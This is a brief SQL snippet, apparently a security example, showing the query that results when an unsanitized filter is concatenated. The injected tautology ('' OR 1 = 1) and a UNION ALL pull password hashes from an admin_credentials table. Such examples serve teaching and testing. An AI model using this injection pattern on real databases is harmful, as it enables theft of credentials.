-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, tracking_id
FROM shipments
WHERE tracking_id = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
